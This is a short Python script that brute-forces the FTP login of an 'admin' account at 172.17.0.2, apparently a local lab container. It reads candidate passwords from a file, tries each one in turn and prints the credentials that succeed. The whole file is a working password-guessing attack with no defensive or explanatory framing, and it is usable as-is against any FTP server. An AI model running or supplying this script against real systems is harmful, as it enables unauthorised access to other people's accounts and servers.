from ftplib import FTP

host = "172.17.0.2"
username = "admin"

with open("passwords.txt") as f:
    passwords = [line.strip() for line in f]

for password in passwords:
    try:
        ftp = FTP()
        ftp.connect(host, 21, timeout=3)
        ftp.login(username, password)

        print(f"[+] SUCCESS: {username}:{password}")
        ftp.quit()
        break

    except Exception:
        print(f"[-] Failed: {password}")
